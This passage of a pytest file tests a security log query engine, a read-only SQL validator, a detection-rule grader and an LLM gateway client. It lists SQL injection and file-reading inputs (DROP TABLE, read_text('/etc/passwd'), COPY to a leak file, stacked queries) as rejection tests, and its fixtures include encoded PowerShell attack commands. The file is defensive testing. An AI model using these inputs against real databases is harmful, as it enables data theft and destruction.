                "* | stats count, dc(src_endpoint.ip) as unique_ips by metadata.log_source | sort -count"
            )
            assert res_dc.ok
            cs_row = next(r for r in res_dc.rows if r["metadata.log_source"] == "crowdstrike")
            assert cs_row["count"] == 2
            assert cs_row["unique_ips"] == 2

    def test_four_arm_ablation_table_and_tool_gating(self) -> None:
        events = _sample_events()
        events[0]["raw_vendor_log"] = "CEF:0|CrowdStrike|Falcon|1.0|ProcessRollup2|host=wkst-fin-04 user=jdoe cmd=powershell.exe"
        enrichment = EnrichmentTables(
            dhcp_leases=[
                {
                    "ip": "10.10.4.22",
                    "hostname": "wkst-fin-04",
                    "lease_start": "2025-12-01T08:00:00Z",
                    "lease_end": "2025-12-01T16:00:00Z",
                }
            ],
            asset_inventory=[
                {"hostname": "wkst-fin-04", "criticality": "standard", "allow_containment": True}
            ],
            change_history=[
                {"change_id": "CHG-999", "hostname": "wkst-eng-01", "status": "approved"}
            ],
            identity_aliases=[{"canonical_user": "jdoe", "alias": "jdoe@corp.local"}],
            sensor_health=[{"sensor": "zeek_dns", "status": "healthy", "drop_rate_pct": 0.0}],
        )

        # Arm A: RAW -> ONLY raw_events; search_npl, events view, get_prevalence, auxiliary tables unavailable
        with OcsfQueryEngine(events, enrichment=enrichment, ablation_arm=AblationArm.RAW) as raw_eng:
            assert raw_eng.available_tables == ("raw_events",)
            assert raw_eng.valid_event_ids == {"evt-001", "evt-002", "evt-003", "evt-004", "evt-005"}

            npl_raw = raw_eng.search_npl('actor.user.name="jdoe"')
            assert not npl_raw.ok
            assert npl_raw.error == "OCSF normalization unavailable in raw ablation arm; query raw_events with run_sql"

            ocsf_sql = raw_eng.run_sql("SELECT * FROM events LIMIT 5")
            assert not ocsf_sql.ok
            assert ocsf_sql.error == "OCSF normalization unavailable in raw ablation arm; query raw_events with run_sql"

            raw_sql = raw_eng.run_sql("SELECT id, source_type, raw_log FROM raw_events WHERE raw_log ILIKE '%CEF:0%'")
            assert raw_sql.ok
            assert [r["id"] for r in raw_sql.rows] == ["evt-001"]

            assert raw_eng.get_prevalence("actor.user.name", "jdoe")["ok"] is False
            assert raw_eng.get_entity_history("jdoe")["ok"] is False
            assert not raw_eng.run_sql("SELECT * FROM dhcp_leases").ok
            assert not raw_eng.run_sql("SELECT * FROM behavior_ledger").ok

        # Arm B: OCSF -> events/ocsf_events + search_npl, NO behavior_ledger, NO enrichment, NO get_prevalence
        with OcsfQueryEngine(events, enrichment=enrichment, ablation_arm=AblationArm.OCSF) as ocsf_eng:
            assert ocsf_eng.available_tables == ("ocsf_events", "events")
            assert ocsf_eng.search_npl('actor.user.name="jdoe"').ok
            assert not ocsf_eng.run_sql("SELECT * FROM behavior_ledger").ok
            assert not ocsf_eng.run_sql("SELECT * FROM dhcp_leases").ok
            assert ocsf_eng.get_prevalence("actor.user.name", "jdoe")["ok"] is False
            assert ocsf_eng.get_entity_history("jdoe")["ok"] is False

        # Arm C: LEDGER -> OCSF + behavior_ledger + get_prevalence, NO auxiliary enrichment tables
        with OcsfQueryEngine(events, enrichment=enrichment, ablation_arm=AblationArm.LEDGER) as ledger_eng:
            assert ledger_eng.available_tables == ("ocsf_events", "events", "behavior_ledger")
            bl_res = ledger_eng.run_sql(
                "SELECT entity_value, observed_count, prevalence_pct FROM behavior_ledger "
                "WHERE field_name = 'actor.user.name' AND entity_value = 'jdoe'"
            )
            assert bl_res.ok
            assert bl_res.rows[0]["observed_count"] == 3
            assert bl_res.rows[0]["prevalence_pct"] == 60.0

            prev = ledger_eng.get_prevalence("actor.user.name", "jdoe")
            assert prev["ok"] is True
            assert prev["count"] == 3
            assert not ledger_eng.run_sql("SELECT * FROM dhcp_leases").ok
            assert ledger_eng.get_entity_history("jdoe")["ok"] is False

        # Arm D: NANO_FULL -> OCSF + behavior_ledger + all 5 enrichment tables + get_entity_history
        with OcsfQueryEngine(events, enrichment=enrichment, ablation_arm=AblationArm.NANO_FULL) as full_eng:
            assert set(full_eng.available_tables) == {
                "ocsf_events",
                "events",
                "behavior_ledger",
                "dhcp_leases",
                "asset_inventory",
                "change_history",
                "identity_aliases",
                "sensor_health",
            }
            join_res = full_eng.run_sql(
                'SELECT e.id, d.hostname, a.criticality FROM events e '
                'JOIN dhcp_leases d ON e."src_endpoint.ip" = d.ip '
                'JOIN asset_inventory a ON d.hostname = a.hostname '
                "WHERE e.id = 'evt-003'"
            )
            assert join_res.ok
            assert join_res.rows == [{"id": "evt-003", "hostname": "wkst-fin-04", "criticality": "standard"}]
            assert full_eng.get_entity_history("jdoe", entity_type="user")["ok"] is True

    def test_duckdb_sql_dotted_and_snake_case_views(self) -> None:
        with OcsfQueryEngine(_sample_events()) as eng:
            # Dotted OCSF columns on `events` view
            res_dotted = eng.run_sql(
                'SELECT id, "actor.user.name", "process.name", "query.hostname", "cloud.account.uid" '
                'FROM events WHERE "actor.user.name" = \'jdoe\' ORDER BY id ASC'
            )
            assert res_dotted.ok
            assert res_dotted.total_matched == 3
            assert res_dotted.rows[0]["id"] == "evt-001"
            assert res_dotted.rows[0]["process.name"] == "powershell.exe"
            assert res_dotted.rows[1]["query.hostname"] == "c2-drop.evil-example.test"

            # Snake_case SQL on `ocsf_events` + CTE
            res_cte = eng.run_sql(
                "WITH cs AS (SELECT id, actor_user_name, process_name FROM ocsf_events "
                "WHERE metadata_log_source = 'crowdstrike') "
                "SELECT * FROM cs ORDER BY id ASC",
                limit=1,
            )
            assert res_cte.ok
            assert res_cte.total_matched == 2
            assert len(res_cte.rows) == 1
            assert res_cte.rows[0]["id"] == "evt-001"

            # Legitimate SELECT containing 'DROP' inside a string literal is allowed
            res_lit = eng.run_sql("SELECT id FROM events WHERE message ILIKE '%DROP%'")
            assert res_lit.ok
            assert {r["id"] for r in res_lit.rows} == {"evt-002", "evt-005"}

    @pytest.mark.parametrize(
        "bad_sql",
        [
            "DROP TABLE ocsf_events",
            "DELETE FROM ocsf_events WHERE id = 'evt-001'",
            "INSERT INTO ocsf_events (id) VALUES ('evil')",
            "UPDATE ocsf_events SET message = 'pwned'",
            "COPY ocsf_events TO '/tmp/leak.csv'",
            "ATTACH '/tmp/evil.duckdb' AS evil",
            "SELECT * FROM read_csv_auto('/etc/passwd')",
            "SELECT * FROM read_parquet('/tmp/data.parquet')",
            "SELECT * FROM read_text('/etc/passwd')",
            "SELECT * FROM glob('/etc/*')",
            "SELECT id FROM events; DROP TABLE ocsf_events",
            "WITH x AS (SELECT 1) DELETE FROM ocsf_events",
            "/* bypass */ DROP TABLE ocsf_events",
            "PRAGMA database_list",
        ],
    )
    def test_sql_injection_and_ddl_rejected(self, bad_sql: str) -> None:
        with OcsfQueryEngine(_sample_events()) as eng:
            res = eng.run_sql(bad_sql)
            assert not res.ok
            assert res.error is not None
            check = eng.run_sql("SELECT COUNT(*) AS n FROM ocsf_events")
            assert check.ok and check.rows[0]["n"] == 5

        with pytest.raises(ValueError):
            validate_readonly_sql(bad_sql)

    def test_post_truncation_grounding_and_no_prevalence_credit(self) -> None:
        edr = {"host": "wkst-fin-04", "sensor_status": "online", "isolated": False}
        # 1. auto_record_seen=False: queries do NOT credit seen_event_ids until record_delivered_ids()
        with OcsfQueryEngine(_sample_events(), edr_context=edr, auto_record_seen=False) as eng:
            assert eng.valid_event_ids == {"evt-001", "evt-002", "evt-003", "evt-004", "evt-005"}
            assert eng.seen_event_ids == set()

            r1 = eng.search_npl('actor.user.name="jdoe"')
            assert r1.ok and len(r1.rows) == 3
            assert eng.seen_event_ids == set()

            r2 = eng.run_sql("SELECT id FROM events")
            assert r2.ok and len(r2.rows) == 5
            assert eng.seen_event_ids == set()

            # Simulate 12k truncation where only evt-001 and evt-002 survived delivery
            added = eng.record_delivered_ids(["evt-001", "evt-002", "evt-hallucinated"])
            assert added == {"evt-001", "evt-002"}
            assert eng.seen_event_ids == {"evt-001", "evt-002"}

            # Prevalence NEVER credits sample_event_ids!
            prev = eng.get_prevalence("actor.user.name", "jdoe")
            assert prev["ok"] is True
            assert prev["count"] == 3
            assert prev["total_events"] == 5
            assert prev["percentage"] == 60.0
            assert "evt-003" in prev["sample_event_ids"]
            assert "evt-003" not in eng.seen_event_ids

        # 2. Even with auto_record_seen=True, get_prevalence STILL NEVER credits sample_event_ids!
        with OcsfQueryEngine(_sample_events(), edr_context=edr, auto_record_seen=True) as eng2:
            prev2 = eng2.get_prevalence("actor.user.name", "jdoe")
            assert prev2["count"] == 3
            assert set(prev2["sample_event_ids"]) == {"evt-001", "evt-002", "evt-003"}
            assert eng2.seen_event_ids == set()

            # EDR context returns defensive copy
            ctx = eng2.get_edr_context()
            assert ctx == edr
            ctx["isolated"] = True
            assert eng2.get_edr_context()["isolated"] is False

    def test_hardened_get_entity_history_canonical_columns_only_and_limit_cap(self) -> None:
        events = [
            {
                "id": f"evt-h-{i:02d}",
                "timestamp": f"2027-01-10T10:{i:02d}:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-fin-04",
                "src_endpoint.ip": "10.10.4.22",
                "actor.user.name": "jdoe",
                "process.name": "cmd.exe",
                "message": "Routine shell activity",
            }
            for i in range(15)
        ] + [
            {
                # Mentions 'jdoe' and 'wkst-fin-04' ONLY inside message & unmapped — MUST NOT leak!
                "id": "evt-msg-leak",
                "timestamp": "2027-01-10T10:30:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-other-99",
                "src_endpoint.ip": "10.10.99.99",
                "actor.user.name": "other_user",
                "process.name": "notepad.exe",
                "message": "Ticket comment mentioning jdoe and wkst-fin-04 and 10.10.4.22",
                "unmapped.note": "jdoe wkst-fin-04",
            },
            {
                # Auth event where jdoe is in user.name (3002)
                "id": "evt-auth-jdoe",
                "timestamp": "2027-01-10T10:35:00Z",
                "class_uid": 3002,
                "metadata.log_source": "okta",
                "user.name": "jdoe",
                "src_endpoint.ip": "198.51.100.5",
                "message": "SSO sign-in",
            },
        ]

        with OcsfQueryEngine(events, auto_record_seen=False) as eng:
            # User lookup matches both user.name (3002) & actor.user.name (1007), NEVER message/raw_event_json!
            hist_user = eng.get_entity_history("jdoe", entity_type="user", limit=10)
            assert hist_user["ok"] is True
            assert hist_user["event_count"] == 16
            assert hist_user["total_matched"] == 16
            assert hist_user["returned_count"] == 10
            assert hist_user["truncated"] is True
            assert len(hist_user["event_ids"]) == 10
            assert len(hist_user["timeline"]) == 10
            assert "evt-msg-leak" not in hist_user["event_ids"]
            assert hist_user["counts_by_log_source"] == {"crowdstrike": 15, "okta": 1}
            assert hist_user["counts_by_class_uid"] == {"1007": 15, "3002": 1}

            # Host lookup queries ONLY device.hostname / src_endpoint.hostname
            hist_host = eng.get_entity_history("wkst-fin-04", entity_type="host", limit=5)
            assert hist_host["ok"] is True
            assert hist_host["total_matched"] == 15
            assert hist_host["returned_count"] == 5
            assert "evt-msg-leak" not in hist_host["event_ids"]
            assert "evt-auth-jdoe" not in hist_host["event_ids"]

            # IP lookup queries ONLY src_endpoint.ip / dst_endpoint.ip
            hist_ip = eng.get_entity_history("10.10.4.22", entity_type="ip", limit=20)
            assert hist_ip["ok"] is True
            assert hist_ip["total_matched"] == 15
            assert "evt-msg-leak" not in hist_ip["event_ids"]

            # Unspecified entity_type STILL never matches message/raw_event_json
            hist_any = eng.get_entity_history("jdoe", limit=20)
            assert hist_any["total_matched"] == 16
            assert "evt-msg-leak" not in hist_any["event_ids"]

            # Invalid entity_type returns explicit error
            bad_type = eng.get_entity_history("jdoe", entity_type="bogus")
            assert bad_type["ok"] is False

    def test_track4_evaluate_npl_rule_behavioral_vs_hardcoded_and_strict_ocsf(self) -> None:
        incident_events = [
            {
                "id": "evt_01JINC0001",
                "timestamp": "2027-01-12T14:00:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-fin-04",
                "src_endpoint.ip": "10.10.4.22",
                "actor.user.name": "jdoe",
                "process.parent_process.name": "winword.exe",
                "process.name": "powershell.exe",
                "process.cmd_line": "powershell.exe -nop -w hidden -enc SQBFAFgA",
                "message": "Process creation",
            },
            {
                "id": "evt_01JINC0002",
                "timestamp": "2027-01-12T14:01:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-fin-04",
                "src_endpoint.ip": "10.10.4.22",
                "actor.user.name": "jdoe",
                "process.parent_process.name": "explorer.exe",
                "process.name": "chrome.exe",
                "process.cmd_line": "chrome.exe https://intranet.acme.example",
                "message": "Process creation",
            },
        ]
        mutated_attack_events = [
            {
                "id": "evt_01JMUT0001",
                "timestamp": "2027-02-03T09:15:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "laptop-hr-88",
                "src_endpoint.ip": "10.44.9.101",
                "actor.user.name": "kpatel",
                "process.parent_process.name": "winword.exe",
                "process.name": "powershell.exe",
                "process.cmd_line": "powershell.exe -WindowStyle Hidden -enc AABBAABB",
                "message": "Process creation",
            }
        ]
        held_out_benign_events = [
            {
                "id": "evt_01JBEN0001",
                "timestamp": "2027-01-14T08:00:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "build-srv-02",
                "src_endpoint.ip": "10.20.1.5",
                "actor.user.name": "svc-deploy",
                "process.parent_process.name": "jenkins.exe",
                "process.name": "powershell.exe",
                "process.cmd_line": "powershell.exe -File C:\\Scripts\\deploy.ps1",
                "message": "Process creation",
            },
            {
                "id": "evt_01JBEN0002",
                "timestamp": "2027-01-14T08:05:00Z",
                "class_uid": 1007,
                "metadata.log_source": "crowdstrike",
                "device.hostname": "wkst-eng-03",
                "src_endpoint.ip": "10.20.2.9",
                "actor.user.name": "asmith",
                "process.parent_process.name": "winword.exe",
                "process.name": "splwow64.exe",
                "process.cmd_line": "splwow64.exe 8192",
                "message": "Process creation",
            },
        ]

        # 1. Good behavioral rule: 100% incident recall + 100% mutation recall + 0 FP
        good = evaluate_npl_rule(
            'class_uid=1007 AND process.parent_process.name="winword.exe" '
            'AND process.name="powershell.exe" AND process.cmd_line=*-enc*',
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert isinstance(good, DetectionEvalResult)
        assert good.compiled_ok is True
        assert good.strict_ocsf_ok is True
        assert good.hardcoded_ioc_rejected is False
        assert good.incident_recall == 1.0
        assert good.mutation_recall == 1.0
        assert good.benign_fp_count == 0
        assert good.benign_total == 2
        assert good.matched_incident_ids == ["evt_01JINC0001"]
        assert good.matched_mutated_ids == ["evt_01JMUT0001"]
        assert good.error is None

        # 2. Hardcoded IP rule: compiles, catches incident, 0% mutation recall!
        hardcoded_ip = evaluate_npl_rule(
            'class_uid=1007 AND src_endpoint.ip="10.10.4.22" AND process.name="powershell.exe"',
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert hardcoded_ip.compiled_ok is True
        assert hardcoded_ip.strict_ocsf_ok is True
        assert hardcoded_ip.hardcoded_ioc_rejected is False
        assert hardcoded_ip.incident_recall == 1.0
        assert hardcoded_ip.mutation_recall == 0.0
        assert hardcoded_ip.benign_fp_count == 0

        # 3. Hardcoded fixture event ID (`evt_...` / `id=`) -> rejected!
        hardcoded_id = evaluate_npl_rule(
            'id="evt_01JINC0001"',
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert hardcoded_id.hardcoded_ioc_rejected is True
        assert hardcoded_id.compiled_ok is False
        assert hardcoded_id.incident_recall == 0.0
        assert hardcoded_id.mutation_recall == 0.0

        # 4. Hardcoded ISO timestamp (`2027-...`) -> rejected!
        hardcoded_ts = evaluate_npl_rule(
            'class_uid=1007 AND timestamp="2027-01-12T14:00:00Z"',
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert hardcoded_ts.hardcoded_ioc_rejected is True
        assert hardcoded_ts.compiled_ok is False
        assert hardcoded_ts.mutation_recall == 0.0

        # 5. Legacy UDM field in detection rule -> strict_ocsf_ok=False!
        legacy_rule = evaluate_npl_rule(
            'class_uid=1007 AND command_line=*-enc*',
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert legacy_rule.compiled_ok is False
        assert legacy_rule.strict_ocsf_ok is False
        assert "Invalid OCSF field 'command_line'" in (legacy_rule.error or "")

        # 6. Aggregated stats behavioral rule maps firing buckets back cleanly
        agg_rule = evaluate_npl_rule(
            'class_uid=1007 AND process.parent_process.name="winword.exe" AND process.cmd_line=*-enc* '
            "| stats count by device.hostname | where count >= 1",
            incident_events=incident_events,
            target_event_ids=["evt_01JINC0001"],
            mutated_attack_events=mutated_attack_events,
            held_out_benign_events=held_out_benign_events,
        )
        assert agg_rule.compiled_ok is True
        assert agg_rule.incident_recall == 1.0
        assert agg_rule.mutation_recall == 1.0
        assert agg_rule.benign_fp_count == 0


# ── 3. Gateway Tests ────────────────────────────────────────────────────────────


class TestGateway:
    def test_provider_config_from_env_and_secret_redaction(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        for key in (
            "CLOUDFLARE_AI_GATEWAY_URL",
            "CF_AIG_AUTH_TOKEN",
            "ANTHROPIC_API_KEY",
            "OPENAI_API_KEY",
            "GEMINI_API_KEY",
            "OPENAI_COMPAT_BASE_URL",
            "OPENAI_COMPAT_API_KEY",
        ):
            monkeypatch.delenv(key, raising=False)

        env_file = tmp_path / ".env"
        env_file.write_text(
            "# comment\n"
            'CLOUDFLARE_AI_GATEWAY_URL="https://gateway.ai.cloudflare.com/v1/acc/gw/compat/"\n'
            "CF_AIG_AUTH_TOKEN=super-secret-cf-token\n"
            "export ANTHROPIC_API_KEY='sk-ant-secret-123'\n"
            "OPENAI_API_KEY=sk-openai-secret-456\n",
            encoding="utf-8",
        )
        cfg = ProviderConfig.from_env(env_file)
        assert cfg.cloudflare_ai_gateway_url == "https://gateway.ai.cloudflare.com/v1/acc/gw"
        assert cfg.cf_aig_auth_token == "super-secret-cf-token"
        assert cfg.anthropic_api_key == "sk-ant-secret-123"
        assert cfg.openai_api_key == "sk-openai-secret-456"
        assert cfg.has_cf_gateway is True

        # Auto-detects .env in cwd when env_file is None
        monkeypatch.chdir(tmp_path)
        cfg_auto = ProviderConfig.from_env()
        assert cfg_auto.cf_aig_auth_token == "super-secret-cf-token"

        # repr MUST NEVER leak secrets
        rendered = repr(cfg)
        assert "super-secret-cf-token" not in rendered
        assert "sk-ant-secret-123" not in rendered
        assert "sk-openai-secret-456" not in rendered
        assert "***" in rendered

    def test_cost_and_neuron_math(self) -> None:
        cf_model = _make_model(provider="workers-ai", input_per_1m=0.45, output_per_1m=1.80)
        # Workers AI with neurons > 0 uses $0.011 / 1,000 neurons
        assert estimate_cost_usd(cf_model, 1000, 500, cached_tokens=0, neurons=1000.0) == pytest.approx(
            0.011
        )
        # Workers AI with neurons == 0 falls back to token pricing
        # 1,000,000 input ($0.45) + 1,000,000 output ($1.80) = $2.25
        assert estimate_cost_usd(cf_model, 1_000_000, 1_000_000, cached_tokens=0, neurons=0.0) == pytest.approx(
            2.25
        )

        # Cached input tokens discounted at 10% (0.1x input_per_1m)
        claude = _make_model(
            model_id="anthropic/claude-sonnet-5",
            slug="claude-sonnet-5",
            provider="anthropic",
            input_per_1m=3.00,
            output_per_1m=15.00,
        )
        # 500k non-cached ($1.50) + 500k cached ($0.15) + 100k output ($1.50) = $3.15
        assert estimate_cost_usd(claude, 1_000_000, 100_000, cached_tokens=500_000, neurons=0.0) == pytest.approx(
            3.15
        )

    def test_tool_call_normalization_openai_and_fenced_fallback(self) -> None:
        model = _make_model()
        tools = [
            {
                "type": "function",
                "function": {
                    "name": "search_npl",
                    "description": "Search OCSF events",
                    "parameters": {"type": "object", "properties": {"query": {"type": "string"}}},
                },
            }
        ]

        # 1. Native OpenAI tool_calls with JSON string arguments AND dict arguments
        openai_data = {
            "choices": [
                {
                    "finish_reason": "tool_calls",
                    "message": {
                        "content": None,
                        "tool_calls": [
                            {
                                "id": "call_1",
                                "type": "function",
                                "function": {
                                    "name": "search_npl",
                                    "arguments": '{"query": "actor.user.name=jdoe"}',
                                },
                            },
                            {
                                "id": "call_2",
                                "type": "function",
                                "function": {
                                    "name": "search_npl",
                                    "arguments": {"query": "dst_port=443"},
                                },
                            },
                        ],
                    },
                }
            ],
            "usage": {"prompt_tokens": 200, "completion_tokens": 40, "neurons": 250},
        }
        resp = parse_openai_response(openai_data, model, tools=tools)
        assert len(resp.tool_calls) == 2
        assert resp.tool_calls[0] == ToolCall(
            id="call_1",
            name="search_npl",
            arguments={"query": "actor.user.name=jdoe"},
            raw_arguments='{"query": "actor.user.name=jdoe"}',
        )
        assert resp.tool_calls[1].arguments == {"query": "dst_port=443"}
        assert resp.neurons == 250.0
        assert resp.cost_usd == pytest.approx(250.0 * 0.000011)

        # 2. Fallback: model emits markdown-fenced JSON in content instead of native tool_calls
        fenced_data = {
            "choices": [
                {
                    "finish_reason": "stop",
                    "message": {
                        "content": '```json\n{"name": "search_npl", "arguments": {"query": "mimikatz"}}\n```',
                    },
                }
            ],
            "usage": {"prompt_tokens": 100, "completion_tokens": 25},
        }
        resp_fb = parse_openai_response(fenced_data, model, tools=tools)
        assert len(resp_fb.tool_calls) == 1
        assert resp_fb.tool_calls[0].name == "search_npl"
        assert resp_fb.tool_calls[0].arguments == {"query": "mimikatz"}
        assert strip_markdown_fences('```json\n{"a": 1}\n```') == '{"a": 1}'

    def test_anthropic_tool_use_normalization(self) -> None:
        claude = _make_model(
            model_id="anthropic/claude-opus-5",
            slug="claude-opus-5",
            provider="anthropic",
            supports_temperature=False,
            input_per_1m=15.0,
            output_per_1m=75.0,
        )
        anth_data = {
            "id": "msg_123",
            "stop_reason": "tool_use",
            "content": [
                {"type": "text", "text": "Let me inspect the PowerShell events."},
                {
                    "type": "tool_use",
                    "id": "toolu_01ABC",
                    "name": "run_sql",
                    "input": {"sql": 'SELECT id FROM events WHERE "process.name" = \'powershell.exe\''},
                },
            ],
            "usage": {
                "input_tokens": 1000,
                "cache_read_input_tokens": 4000,
                "output_tokens": 200,
            },
        }
        resp = parse_anthropic_response(anth_data, claude)
        assert resp.content == "Let me inspect the PowerShell events."
        assert resp.finish_reason == "tool_calls"
        assert len(resp.tool_calls) == 1
        assert resp.tool_calls[0].id == "toolu_01ABC"
        assert resp.tool_calls[0].name == "run_sql"
        assert resp.tool_calls[0].arguments == {
            "sql": 'SELECT id FROM events WHERE "process.name" = \'powershell.exe\''
        }
        assert resp.prompt_tokens == 5000
        assert resp.cached_tokens == 4000
        assert resp.completion_tokens == 200
        assert resp.usage.prompt_tokens == 5000

    async def test_routing_headers_payloads_and_retries(self) -> None:
        recorded: list[tuple[str, dict[str, str], dict[str, Any]]] = []
        attempt_counter = {"count": 0}

        def handler(request: httpx.Request) -> httpx.Response:
            body = json.loads(request.content.decode("utf-8"))
            recorded.append((str(request.url), dict(request.headers), body))

            # Simulate transient 429 then 200 on workers-ai
            if body.get("model") == "workers-ai/@cf/zai-org/glm-5.3":
                attempt_counter["count"] += 1
                if attempt_counter["count"] == 1:
                    return httpx.Response(429, text="rate limited")
                return httpx.Response(
                    200,
                    json={
                        "choices": [{"finish_reason": "stop", "message": {"content": "OK"}}],
                        "usage": {"prompt_tokens": 10, "completion_tokens": 5, "neurons": 100},
                    },
                )

            # Native Anthropic via CF GW
            if str(request.url).endswith("/anthropic/v1/messages"):
                return httpx.Response(
                    200,
                    json={
                        "stop_reason": "tool_use",
                        "content": [
                            {
                                "type": "tool_use",
                                "id": "toolu_99",
                                "name": "search_npl",
                                "input": {"query": "*"},
                            }
                        ],
                        "usage": {"input_tokens": 50, "output_tokens": 20},
                    },
                )

            # Fatal 403 error check
            if body.get("model") == "openai/gpt-forbidden":
                return httpx.Response(403, text="error code: 1010")

            return httpx.Response(
                200,
                json={
                    "choices": [{"finish_reason": "stop", "message": {"content": "OK"}}],
                    "usage": {"prompt_tokens": 10, "completion_tokens": 5},
                },
            )

        cfg = ProviderConfig(
            cloudflare_ai_gateway_url="https://gateway.ai.cloudflare.com/v1/acc/gw",
            cf_aig_auth_token="cf-tok",
            anthropic_api_key="ant-key",
            openai_api_key="oai-key",
        )
        transport = httpx.MockTransport(handler)
        async with httpx.AsyncClient(transport=transport) as http_client:
            gw = GatewayClient(
                cfg,
                max_retries=3,
                base_retry_delay=0.0,
                http_client=http_client,
            )

            # 1. Workers AI -> retries 429, sends User-Agent + cf-aig-authorization + reasoning_effort
            w_model = _make_model(reasoning_effort="low", temperature=0.2)
            r1 = await gw.chat(w_model, [{"role": "user", "content": "hi"}])
            assert r1.content == "OK"
            assert attempt_counter["count"] == 2
            url1, hdr1, body1 = recorded[0]
            assert url1 == "https://gateway.ai.cloudflare.com/v1/acc/gw/compat/chat/completions"
            assert hdr1["user-agent"] == USER_AGENT
            assert hdr1["cf-aig-authorization"] == "Bearer cf-tok"
            assert body1["reasoning_effort"] == "low"
            assert body1["temperature"] == 0.2

            # 2. Anthropic with ANTHROPIC_API_KEY + CF GW -> /anthropic/v1/messages, no temperature
            a_model = _make_model(
                model_id="anthropic/claude-opus-5",
                slug="claude-opus-5",
                provider="anthropic",
                supports_temperature=False,
                reasoning_effort="low",  # must NOT be sent to Anthropic
            )
            r2 = await gw.chat(
                a_model,
                [
                    {"role": "system", "content": "You are a SOC analyst."},
                    {"role": "user", "content": "Investigate"},
                    {
                        "role": "assistant",
                        "content": "",
                        "tool_calls": [
                            {
                                "id": "call_a",
                                "type": "function",
                                "function": {"name": "search_npl", "arguments": '{"query":"*"}'},
                            }
                        ],
                    },
                    {"role": "tool", "tool_call_id": "call_a", "content": '{"rows": []}'},
                ],
                tools=[
                    {
                        "type": "function",
                        "function": {
                            "name": "search_npl",
                            "description": "Search",
                            "parameters": {"type": "object", "properties": {}},
                        },
                    }
                ],
                tool_choice="auto",
            )
            assert len(r2.tool_calls) == 1
            assert r2.tool_calls[0].name == "search_npl"
            url2, hdr2, body2 = recorded[-1]
            assert url2 == "https://gateway.ai.cloudflare.com/v1/acc/gw/anthropic/v1/messages"
            assert hdr2["user-agent"] == USER_AGENT
            assert hdr2["x-api-key"] == "ant-key"
            assert hdr2["anthropic-version"] == ANTHROPIC_VERSION
            assert hdr2["cf-aig-authorization"] == "Bearer cf-tok"
            assert body2["model"] == "claude-opus-5"
            assert "temperature" not in body2
            assert "reasoning_effort" not in body2
            assert body2["system"] == "You are a SOC analyst."
            assert body2["tool_choice"] == {"type": "auto"}

            # 3. Fatal 403 fails immediately without retrying
            before_len = len(recorded)
            bad_model = _make_model(
                model_id="openai/gpt-forbidden", slug="gpt-forbidden", provider="openai"
            )
            with pytest.raises(GatewayHTTPError) as exc_info:
                await gw.chat(bad_model, [{"role": "user", "content": "hi"}])
            assert exc_info.value.status_code == 403
            assert len(recorded) == before_len + 1

            # 4. Probe reports unreachable cleanly on 403
            probe = await gw.probe_model(bad_model)
            assert not probe.reachable
            assert probe.http_status == 403

    async def test_direct_gemini_and_custom_base_url_routing(self) -> None:
        cfg_direct = ProviderConfig(gemini_api_key="gem-key", openai_compat_api_key="compat-key")
        gw = GatewayClient(cfg_direct)

        g_model = _make_model(
            model_id="google-ai-studio/gemini-3.6-flash",
            slug="gemini-3.6-flash",
            provider="google-ai-studio",
            reasoning_effort="low",
        )
        route_g = gw._resolve_route(g_model)
        assert route_g.url == "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions"
        assert route_g.wire_model == "gemini-3.6-flash"
        assert route_g.headers["Authorization"] == "Bearer gem-key"
        assert route_g.headers["User-Agent"] == USER_AGENT
        payload_g = gw._build_payload(route_g, g_model, [{"role": "user", "content": "hi"}], None, None)
        assert payload_g["reasoning_effort"] == "low"
        g_model_no_effort = _make_model(
            model_id="google-ai-studio/gemini-3.6-flash",
            slug="gemini-3.6-flash",
            provider="google-ai-studio",
            reasoning_effort=None,
        )
        payload_g_none = gw._build_payload(route_g, g_model_no_effort, [{"role": "user", "content": "hi"}], None, None)
        assert "reasoning_effort" not in payload_g_none

        custom_model = _make_model(
            model_id="local-llama",
            slug="local-llama",
            provider="custom",
            base_url="http://localhost:8000/v1/",
        )
        route_c = gw._resolve_route(custom_model)
        assert route_c.url == "http://localhost:8000/v1/chat/completions"
        assert route_c.headers["Authorization"] == "Bearer compat-key"

        # Missing credentials raises GatewayConfigError
        workers_model = _make_model(provider="workers-ai")
        with pytest.raises(GatewayConfigError):
            gw._resolve_route(workers_model)

    async def test_anthropic_and_openai_direct_vs_byok_and_timeout_retry(self) -> None:
        # 1. Direct Anthropic (no CF GW) + consecutive tool results merged into one user turn
        anth_direct_gw = GatewayClient(ProviderConfig(anthropic_api_key="ant-direct"))
        claude = _make_model(
            model_id="anthropic/claude-sonnet-5",
            slug="claude-sonnet-5",
            provider="anthropic",
            supports_temperature=False,
        )
        r_ant_direct = anth_direct_gw._resolve_route(claude)
        assert r_ant_direct.url == "https://api.anthropic.com/v1/messages"
        assert r_ant_direct.wire_model == "claude-sonnet-5"
        assert r_ant_direct.headers["x-api-key"] == "ant-direct"
        assert "cf-aig-authorization" not in r_ant_direct.headers

        payload_multi_tool = anth_direct_gw._build_payload(
            r_ant_direct,
            claude,
            [
                {"role": "user", "content": "Investigate"},
                {
                    "role": "assistant",
                    "content": None,
                    "tool_calls": [
                        {"id": "t1", "type": "function", "function": {"name": "a", "arguments": "{}"}},
